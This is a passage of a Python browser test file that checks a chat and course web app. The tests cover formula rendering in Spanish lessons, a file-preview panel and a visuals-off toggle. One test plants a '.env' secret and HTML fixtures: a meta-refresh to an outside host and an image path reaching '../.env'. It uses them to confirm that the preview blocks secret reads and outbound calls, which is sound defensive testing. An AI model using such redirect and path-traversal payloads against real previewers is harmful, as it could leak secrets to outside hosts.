        assert not [u for u in page.seen if "katex" in u.lower() or "visual-frame" in u]
    finally:
        context.close()


@browser_only
@pytest.mark.parametrize("width", [1280, 390])
def test_a_lesson_draws_its_formulas(chromium, tmp_path, width):  # noqa: F811
    browser, expect = chromium
    root = tmp_path / "course"
    shutil.copytree(EXAMPLE, root)
    part = root / "subjects/01-python-basics/01-lists/01-what-a-list-holds.md"
    part.write_text(part.read_text(encoding="utf-8") + "\n\nEl coste es $O(n^2)$, no $5 ni $10.\n\n$$\n" + r"\sum_{i=1}^{n} \frac{i^2 + i + 1}{\sqrt{n}} = " * 6 + "x\n$$\n", encoding="utf-8")
    app = create_app(Settings(data_dir=tmp_path / "data", lang="es", self_update=False, learning_dir=str(root)))
    with chat_site(app) as base:
        page = browser.new_page(viewport={"width": width, "height": 820})
        try:
            page.goto(base + PART1)
            expect(page.locator("huo-math .katex")).to_have_count(2)
            said = page.locator("p", has=page.locator("huo-math"))
            assert said.evaluate("p => p.textContent") == "El coste es $O(n^2)$, no $5 ni $10."
            expect(said).to_match_aria_snapshot('- paragraph:\n  - text: El coste es\n  - math: O ( n 2 )\n  - text: ", no $5 ni $10."')
            # A long one scrolls in its own place, not the page.
            assert page.evaluate("document.documentElement.scrollWidth <= document.documentElement.clientWidth")
            assert page.locator("huo-math[display] .drawn").evaluate("d => d.scrollWidth > d.clientWidth")
        finally:
            page.close()


@browser_only
def test_a_page_of_the_folder_has_the_same_wall_and_its_pictures(chromium, huo, outside):  # noqa: F811
    browser, expect = chromium
    there, _udp, heard = outside
    app = huo[0]
    chat = app.state.agent_chats.get(_start(huo, "claude-code"))
    (chat.folder / "informe").mkdir()
    (chat.folder / "informe/foto uno.png").write_bytes(PNG)
    (chat.folder / ".env").write_text("SECRET=1")
    (chat.folder / "informe/fuera.html").write_text(f"<meta http-equiv=refresh content='0;url=http://{there}/file'><p>hola</p>")
    (chat.folder / "informe/informe.html").write_text(
        "<!doctype html><html><head><title>x</title></head><body><h1>Informe</h1><img id=a src='foto uno.png'><img id=b src='../.env'><img id=c src='http://" + there + "/x.png'></body></html>")
    with chat_site(app) as base:
        page = browser.new_page(viewport={"width": 1280, "height": 820})
        page.set_default_timeout(8000)
        try:
            page.goto(base + f"/chat?agent=claude-code&thread={chat._thread_id}")
            see = lambda path: page.evaluate("p => window.HuoPanel.open('file:' + p)", path)  # noqa: E731
            view = page.locator("[data-workbench] .wb-surface:not([hidden])")
            see("informe/informe.html")
            expect(_inner(view).locator("h1")).to_have_text("Informe")
            assert _inner(view).locator("#a").evaluate("i => i.decode().then(() => i.naturalWidth === 1 && i.src.startsWith('data:image/png'))")
            assert _inner(view).locator("#b").get_attribute("src") == "../.env"
            see("informe/fuera.html")
            page.wait_for_timeout(900)
            assert heard == []
        finally:
            page.close()


@browser_only
def test_off_it_stays_as_code_until_he_asks(chromium, server):  # noqa: F811
    browser, expect = chromium
    from baton import db
    base, history = server
    db.set_meta_value(history.data_dir, "own_chat_visuals", "off")
    context, page = _open(browser, base, history, visual("<p>hola</p>", "Uno"))
    try:
        one = page.locator('[data-visual="Uno"]')
        expect(one.locator("pre")).to_be_visible()
        expect(page.locator("iframe")).to_have_count(0)
        one.get_by_role("button", name="Verlo dibujado").click()
        expect(_inner(one).locator("p")).to_have_text("hola")
    finally:
        context.close()
